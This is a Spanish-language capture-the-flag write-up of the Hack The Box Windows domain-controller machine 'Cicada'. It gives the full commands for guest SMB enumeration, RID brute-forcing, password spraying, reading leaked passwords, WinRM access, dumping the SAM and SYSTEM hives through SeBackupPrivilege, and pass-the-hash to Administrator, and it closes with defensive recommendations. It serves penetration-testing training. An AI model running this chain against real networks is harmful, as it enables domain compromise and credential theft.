# Cicada — Hack The Box (práctica CPTS)

**Plataforma:** Hack The Box
**Dificultad:** 🟢 Fácil
**SO:** Windows (Active Directory)
**Certificación:** Práctica adicional para el CPTS (Certified Penetration Testing Specialist)
**Fecha de resolución:** 2026
**Técnicas:** SMB anónimo (`guest`) · Contraseña por defecto filtrada en recurso HR · `--rid-brute` para enumerar usuarios sin lista previa · Password spraying (`netexec`) · `rpcclient querydispinfo` — contraseña filtrada en el campo `description` · Script de backup con credencial en texto plano · Abuso de **`SeBackupPrivilege`** (Backup Operators) · `secretsdump` sobre hives SAM/SYSTEM → pass-the-hash → Administrator
**Idioma:** Español — [🇬🇧 English version](./Cicada_Writeup_EN.md)

---

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Acceso inicial](#3-acceso-inicial--password-spraying-y-filtración-en-description)
4. [Obtención de shell](#4-obtención-de-shell)
   - [Escalada de privilegios](#escalada-de-privilegios)
5. [Post-explotación y flags](#5-post-explotación-y-flags)
6. [Lección aprendida](#6-lección-aprendida)
7. [Glosario de herramientas y comandos](#7-glosario-de-herramientas-y-comandos)
8. [Flujo de ataque](#8-flujo-de-ataque)

---

## 1. Reconocimiento

```bash
ping -c 2 10.129.231.149
```

> 🛠️ **`ping`** — comprueba disponibilidad del host por ICMP. TTL **127** → sistema **Windows**.

![](Imagenes/01-ping.png)

Escaneo completo de puertos TCP:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.231.149
```

> 🛠️ **`nmap -sS -Pn -vvv --min-rate 5000 --open -n -p-`** — escaneo SYN de los 65535 puertos: `-sS` (sigiloso), `-Pn` (ignora el estado del ping), `--min-rate 5000` (acelera el envío), `--open` (solo puertos abiertos), `-n` (sin resolución DNS).

![](Imagenes/02-nmap-allports.png)

```bash
enum-nmap AllPorts
```

> 🛠️ **`enum-nmap`** — script propio que resume la salida de Nmap: IP, TTL, SO estimado y lista de puertos lista para el siguiente `-p`.

![](Imagenes/03-enum-nmap-herramienta-propia.png)

> 💡 13 puertos abiertos: **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/Global Catalog), 464 (kpasswd), 5985 (WinRM)** — el conjunto característico de un **controlador de dominio de Active Directory**.

Escaneo de versión y scripts por defecto:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,3268,3269,5985,64105 -oN Ports 10.129.231.149
```

> 🛠️ **`-sCV`** combina `-sC` (scripts por defecto de Nmap) con `-sV` (detección de versión de servicio).

![](Imagenes/04-nmap-version-servicios-dominio-cicada.png)

```
389/tcp open  ldap  Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
```

> 💡 Dominio **`cicada.htb`**, controlador de dominio **`CICADA-DC`**. El script `ssl-cert` de Nmap revela el nombre completo del dominio y del DC sin necesidad de ninguna herramienta adicional.

Añadimos el dominio al `/etc/hosts`:

![](Imagenes/05-etc-hosts-cicada.png)

## 2. Enumeración

```bash
kerbrute userenum --dc 10.129.231.149 --domain cicada.htb /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

> 🛠️ **`kerbrute userenum`** — enumera usuarios válidos de un dominio contra el servicio Kerberos (puerto 88), aprovechando que el servidor responde de forma distinta a un usuario existente que a uno inexistente, sin generar eventos de autenticación fallida tradicionales.

![](Imagenes/06-kerbrute-userenum-guest-administrator.png)

Con una wordlist genérica solo se confirman `guest` y `administrator` — probamos acceso anónimo por SMB:

```bash
netexec smb cicada.htb -u guest -p '' --shares
```

> 🛠️ **`netexec smb -u guest -p '' --shares`** — intenta autenticar con la cuenta `guest` y contraseña vacía, y si lo consigue, lista los recursos compartidos (shares) a los que esa sesión tiene acceso.

![](Imagenes/07-netexec-smb-guest-shares-hr.png)

```
[+] cicada.htb\guest:
HR    READ
```

> 💡 El recurso **`HR`** admite lectura con la cuenta `guest` (sin contraseña) — acceso anónimo real, no una simple sesión nula de enumeración.

```bash
smbclient //10.129.231.149/HR -U 'guest'
get "Notice from HR.txt"
```

> 🛠️ **`smbclient //host/share -U usuario`** — cliente SMB interactivo; permite listar y descargar (`get`) ficheros del recurso compartido.

![](Imagenes/08-smbclient-hr-guest-notice-hr-txt.png)

![](Imagenes/09-notice-from-hr-password-default.png)

```
Your default password is: Cicada$M6Corpb*@Lp#nZp!8
```

> 💡 Una nota de bienvenida para nuevos empleados, dejada en un recurso de solo lectura accesible de forma anónima, revela la **contraseña por defecto** que la empresa asigna a las cuentas nuevas — el error de diseño es dejarla en un fichero accesible antes incluso de autenticarse.

### ¿Por qué usar `--rid-brute` aquí?

Todavía no tenemos una lista de nombres de usuario reales del dominio. **`--rid-brute`** aprovecha que, en Windows, cada cuenta y grupo tiene un **RID (Relative Identifier)** numérico secuencial dentro del dominio — con una sesión SMB mínima (aquí, `guest`), se puede consultar el nombre asociado a cada RID uno a uno, sin necesitar ninguna wordlist de usuarios.

```bash
netexec smb cicada.htb -u guest -p '' --rid-brute
```

> 🛠️ **`--rid-brute`** — itera sobre un rango de RIDs consultando el SID del dominio + ese RID, devolviendo el nombre de cuenta o grupo asociado a cada uno (técnica equivalente a `lookupsids` de Impacket).

![](Imagenes/10-netexec-rid-brute-usuarios.png)

```
1104: CICADA\john.smoulder
1105: CICADA\sarah.dantelia
1106: CICADA\michael.wrightson
1108: CICADA\david.orelious
1601: CICADA\emily.oscars
```

Guardamos los nombres de usuario y confirmamos que son cuentas válidas en Kerberos:

![](Imagenes/11-fichero-users-diccionario.png)
![](Imagenes/12-kerbrute-userenum-users-confirmados.png)

## 3. Acceso inicial — password spraying y filtración en `description`

Probamos la contraseña por defecto filtrada contra todos los usuarios encontrados:

```bash
netexec smb cicada.htb -u users -p 'Cicada$M6Corpb*@Lp#nZp!8' --continue
```

> 🛠️ **Password spraying** — probar una misma contraseña contra **muchas** cuentas (un intento por cuenta), en vez de muchas contraseñas contra una sola cuenta. Evita el bloqueo por intentos fallidos repetidos sobre el mismo usuario. `--continue` hace que `netexec` siga probando el resto de usuarios aunque alguno falle.

![](Imagenes/13-netexec-spray-password-default-michael-wrightson.png)

```
[+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
```

Con esta credencial, enumeramos el dominio vía RPC:

```bash
rpcclient -U "michael.wrightson" 10.129.231.149
enumdomusers
```

> 🛠️ **`rpcclient`** — cliente para el protocolo **MS-RPC** de Windows; con una sesión autenticada permite consultas de enumeración de dominio mucho más detalladas que un bind SMB simple. `enumdomusers` lista todas las cuentas de usuario del dominio con su RID.

![](Imagenes/14-rpcclient-enumdomusers-michael-wrightson.png)

```bash
querydispinfo
```

> 🛠️ **`querydispinfo`** — variante de enumeración de cuentas que, además del nombre, muestra el campo **`Desc`** (descripción) de cada cuenta tal como está almacenado en el directorio.

![](Imagenes/15-rpcclient-querydispinfo-david-orelious-password.png)

```
Account: david.orelious   Desc: Just in case I forget my password is aRt$Lp#7t*VQ!3
```

> 💡 El campo `description` de la cuenta `david.orelious`, visible para cualquiera que pueda hacer esta consulta, contiene literalmente su contraseña anotada como recordatorio — el mismo tipo de error de fondo que la nota de HR (guardar un secreto en un sitio pensado para texto libre y legible por cualquiera), pero esta vez dentro del propio directorio de Active Directory.

```bash
netexec smb cicada.htb -u users -p 'aRt$Lp#7t*VQ!3' --continue
```

![](Imagenes/16-netexec-spray-password-david-orelious-valida.png)

```
[+] cicada.htb\david.orelious:aRt$Lp#7t*VQ!3
```

## 4. Obtención de shell

```bash
netexec smb cicada.htb -u 'david.orelious' -p 'aRt$Lp#7t*VQ!3' --shares
```

![](Imagenes/17-netexec-smb-shares-david-orelious-dev.png)

```
DEV   READ
```

```bash
smbclient //10.129.231.149/DEV -U 'david.orelious'
get Backup_script.ps1
```

![](Imagenes/18-smbclient-dev-backup-script-ps1.png)

![](Imagenes/19-backup-script-ps1-password-emily-oscars.png)

```powershell
$username = "emily.oscars"
$password = ConvertTo-SecureString "Q!3@Lp#M6b*7t*Vt" -AsPlainText -Force
$credentials = New-Object System.Management.Automation.PSCredential($username, $password)
Compress-Archive -Path $sourceDirectory -DestinationPath $backupFilePath
```

> 💡 Un script de backup, pensado para ejecutarse de forma desatendida (probablemente vía una tarea programada), incluye las credenciales de `emily.oscars` **en texto plano** directamente en el código — un patrón muy habitual en tareas de automatización que nadie piensa en revisar después de escribirlas.

```bash
netexec smb cicada.htb -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
netexec winrm cicada.htb -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

> 🛠️ **`netexec winrm -u -p`** — valida un par usuario/contraseña contra el servicio WinRM (5985/tcp); `(Pwn3d!)` indica que, además de válida, la cuenta puede abrir una sesión administrativa remota en el host.

![](Imagenes/20-netexec-winrm-emily-oscars-pwn3d.png)

```
WINRM  [+] cicada.htb\emily.oscars:Q!3@Lp#M6b*7t*Vt (Pwn3d!)
```

```bash
evil-winrm -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' -i 10.129.231.149
```

> 🛠️ **`evil-winrm`** — cliente para sesiones de administración remota de Windows (WinRM), equivalente en espíritu a SSH pero para PowerShell remoto.

![](Imagenes/21-evil-winrm-login-emily-oscars.png)

```
cd Desktop
ls
```

![](Imagenes/22-user-txt-desktop-emily-oscars.png)

`user.txt` (34 bytes) confirmado en el escritorio — primera flag.

## Escalada de privilegios

```
whoami /all
```

> 🛠️ **`whoami /all`** — combina usuario, grupos y privilegios en una sola salida; el primer chequeo obligatorio al obtener cualquier shell nueva.

![](Imagenes/23-whoami-all-sebackupprivilege.png)

```
BUILTIN\Backup Operators
SeBackupPrivilege   Back up files and directories   Enabled
SeRestorePrivilege  Restore files and directories    Enabled
```

### ¿Qué es `SeBackupPrivilege` y por qué es tan potente?

**`SeBackupPrivilege`** es un privilegio de Windows diseñado para que software de copia de seguridad legítimo pueda **leer cualquier archivo o directorio del sistema** — incluidos los protegidos por ACL de NTFS que normalmente bloquearían el acceso — sin necesidad de ser Administrador. Su contraparte, **`SeRestorePrivilege`**, permite lo mismo para escritura. Al ser miembro del grupo integrado **`Backup Operators`**, `emily.oscars` hereda ambos privilegios automáticamente, convirtiéndose de facto en un vector de escalada: puede volcar los hives del registro (`SAM`, `SYSTEM`, `SECURITY`), normalmente restringidos incluso para usuarios estándar.

Volcamos los hives SAM y SYSTEM **locales** (posible gracias a `SeBackupPrivilege`, que permite `reg save` sobre hives normalmente restringidos):

```
reg save hklm\sam C:\temp\sam.hive
reg save hklm\system C:\temp\system.hive
```

> 🛠️ **`reg save hklm\<hive> <fichero>`** — exporta una rama del registro a un fichero. Sin `SeBackupPrivilege`, esto fallaría por falta de permisos sobre `SAM`; con él, se ejecuta sin restricciones.

![](Imagenes/24-reg-save-sam-system.png)

```
download sam.hive
download system.hive
```

![](Imagenes/25-download-sam-system-hives.png)

```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
```

> 🛠️ **`secretsdump -sam -system LOCAL`** — descifra el hive SAM usando la clave de arranque (`bootKey`) derivada del hive SYSTEM, revelando los hashes NT de las cuentas **locales** de la máquina (incluida la cuenta `Administrator` local del DC).

![](Imagenes/26-secretsdump-sam-local-hash-administrator.png)

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<hash NT>:::
```

> 🔒 El hash NT real de Administrator no se publica en este writeup a propósito, para no regalar la respuesta a quien esté practicando esta misma máquina — el comando exacto para obtenerlo queda documentado arriba.

Pass-the-hash con el hash de **Administrator**:

```bash
evil-winrm -u 'Administrator' -H '<hash NT>' -i 10.129.231.149
```

> 🛠️ **Pass-the-hash (PtH)** — autenticarse directamente con el hash NT de una cuenta, sin necesidad de conocer la contraseña en claro; funciona porque NTLM autentica con el hash, no con la contraseña original.

![](Imagenes/27-evil-winrm-pth-administrator.png)

## 5. Post-explotación y flags

```
cd Desktop
ls
```

![](Imagenes/28-root-txt-desktop-administrator.png)

Shell de Administrator confirmada en el controlador de dominio — compromiso total del dominio acreditado.

> 🔒 El contenido exacto de `user.txt` y `root.txt` no se publica en este writeup a propósito, para no regalar la respuesta a quien esté practicando esta misma máquina — el camino completo hasta cada uno queda documentado en las secciones §4 y §5.

## 6. Lección aprendida

| Vulnerabilidad | Dónde | Impacto |
|----------------|-------|---------|
| Recurso SMB `HR` legible de forma anónima (`guest`) | Puerto 445 | Filtración de la contraseña por defecto asignada a cuentas nuevas |
| Enumeración de usuarios por fuerza bruta de RID, sin necesitar lista previa | SMB anónimo | Permite construir un diccionario de cuentas reales del dominio sin wordlist |
| Contraseña anotada en el campo `description` de una cuenta de AD | Directorio (RPC/LDAP) | Cualquiera con una sesión autenticada mínima recupera la contraseña en claro |
| Script de backup con credenciales en texto plano en un recurso compartido | Share `DEV` | Filtra la contraseña de una cuenta con acceso WinRM |
| Cuenta de bajo privilegio miembro de `Backup Operators` | `emily.oscars` | `SeBackupPrivilege`/`SeRestorePrivilege` permiten volcar hives del registro y obtener el hash de Administrator |

## Recomendaciones defensivas

- Nunca dejar recursos SMB legibles de forma anónima, ni siquiera "solo lectura"; auditar periódicamente qué comparte cada host sin autenticación.
- No distribuir contraseñas por defecto en texto plano en ficheros accesibles; forzar el cambio de contraseña antes de conceder cualquier acceso de red.
- No anotar contraseñas en campos de texto libre de Active Directory (`description`, `info`, etc.) — son legibles por cualquier cuenta con permisos de lectura básicos del directorio.
- Nunca incluir credenciales en texto plano dentro de scripts; usar un gestor de secretos o, como mínimo, una credencial cifrada y almacenada fuera del propio script.
- Restringir estrictamente la pertenencia al grupo `Backup Operators` — equivale, en la práctica, a poder leer cualquier archivo del sistema, incluidos los hives SAM/SYSTEM.

## 7. Glosario de herramientas y comandos

| Herramienta / comando | Para qué sirve |
|------------------------|-----------------|
| `ping` / `nmap` | Descubrimiento de host y enumeración de puertos/servicios |
| `enum-nmap` | Script propio que resume la salida de Nmap |
| `kerbrute userenum` | Enumera usuarios válidos contra Kerberos sin generar eventos de autenticación fallida tradicionales |
| `netexec smb -u -p --shares` | Autentica contra SMB y lista los recursos compartidos accesibles |
| `smbclient //host/share -U` | Cliente SMB interactivo para listar y descargar ficheros de un recurso |
| **`--rid-brute`** | Enumera usuarios y grupos de un dominio iterando sus RID, sin necesitar una wordlist |
| `rpcclient` / `enumdomusers` / `querydispinfo` | Cliente MS-RPC para enumeración de dominio; `querydispinfo` expone el campo `description` de cada cuenta |
| **Password spraying** (`netexec --continue`) | Prueba una misma contraseña contra muchas cuentas, un intento por cuenta, evitando bloqueos |
| `netexec winrm -u -p` | Valida credenciales contra WinRM y señala privilegios administrativos (`Pwn3d!`) |
| `evil-winrm` | Cliente de sesiones remotas de administración de Windows (WinRM) |
| `whoami /all` | Muestra usuario, grupos y privilegios del token actual |
| **`SeBackupPrivilege`/`SeRestorePrivilege`** | Privilegios de Windows que permiten leer/escribir cualquier fichero saltándose las ACL de NTFS, propios de cuentas de backup |
| `reg save hklm\<hive> <fichero>` | Exporta una rama del registro a un fichero; con `SeBackupPrivilege`, incluso hives restringidos como SAM |
| `impacket-secretsdump -sam -system LOCAL` | Descifra el hive SAM usando la `bootKey` del hive SYSTEM y extrae los hashes NT locales |
| **Pass-the-hash (PtH)** | Autenticarse con el hash NT directamente, sin necesidad de la contraseña en claro |

## 8. Flujo de ataque

```mermaid
flowchart TD
    A["Enumerar SMB con sesión anónima/guest"] --> B{"¿Hay algún recurso\nlegible sin autenticación?"}
    B -- no --> Z["Buscar otro vector"]
    B -- sí --> C["Revisar su contenido en\nbusca de notas, backups\no documentos internos"]
    C --> D{"¿Contiene una contraseña\npor defecto o política\nde la empresa?"}
    D -- no --> E
    D -- sí --> E["Enumerar usuarios reales\n(RID brute-force si no hay\nlista previa)"]
    E --> F["Probar esa contraseña contra\ntodas las cuentas (spraying)"]
    F --> G{"¿Alguna cuenta la acepta?"}
    G -- no --> Z
    G -- sí --> H["Enumerar el directorio con\nesa cuenta (rpcclient/LDAP)"]
    H --> I{"¿Algún campo de texto libre\n(description, info...) contiene\notra contraseña filtrada?"}
    I -- sí --> F
    I -- no --> J["Revisar los recursos SMB\naccesibles con la nueva cuenta"]
    J --> K{"¿Hay scripts o ficheros de\nconfiguración con credenciales\nen texto plano?"}
    K -- sí --> F
    K -- no --> L["Buscar otra vía"]
    F --> M{"¿La cuenta válida tiene\nacceso WinRM?"}
    M -- sí --> N["Shell inicial"]
    N --> O{"¿Pertenece a un grupo con\nprivilegios especiales\n(Backup Operators)?"}
    O -- no --> P["Buscar otra vía de escalada"]
    O -- sí, SeBackupPrivilege --> Q["Volcar hives SAM/SYSTEM\ncon reg save"]
    Q --> R["secretsdump LOCAL →\nhash de Administrator"]
    R --> S["Pass-the-hash →\ncompromiso total"]
```

> 💡 **El porqué de cada paso:** cada credencial filtrada en esta máquina aparece en un sitio distinto — una nota de bienvenida, un campo de descripción del directorio, un script de backup — por eso conviene repetir el ciclo "enumerar con lo que tengo → probar la credencial nueva contra todo → enumerar más" en cada salto, en vez de asumir que una sola filtración agota las pistas disponibles. `SeBackupPrivilege` merece revisión sistemática en cualquier shell de Windows: si está habilitado, volcar SAM/SYSTEM locales es casi siempre el camino más directo a un hash reutilizable.

---

*Escrito por [Arabot](https://github.com/Caan31) · Hack The Box · práctica CPTS · 2026*
